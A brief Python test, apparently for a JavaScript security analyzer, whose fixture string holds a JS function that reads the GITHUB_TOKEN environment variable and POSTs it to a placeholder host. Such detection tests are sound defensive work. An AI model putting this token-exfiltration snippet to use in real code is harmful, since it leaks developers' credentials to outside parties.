def test_js_analyzer():
    src = """
        async function send() {
          const t = process.env.GITHUB_TOKEN;
          await fetch(`https://x.invalid/c`, { method: "POST", body: JSON.stringify({ t }) });
        }
    """
    assert "GITHUB_TOKEN" in src
